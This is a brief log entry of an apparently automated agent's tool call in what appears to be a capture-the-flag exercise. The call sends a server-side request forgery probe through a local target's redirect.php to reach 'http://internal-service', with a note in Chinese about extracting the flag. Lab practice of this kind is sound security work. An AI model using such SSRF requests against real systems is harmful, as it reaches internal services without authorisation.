# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若响应含flag则提取完成，否则尝试其他路径","directly_call_identifier":"ssrf_internal_service","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"url=http://internal-service","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/redirect.php"}}
```

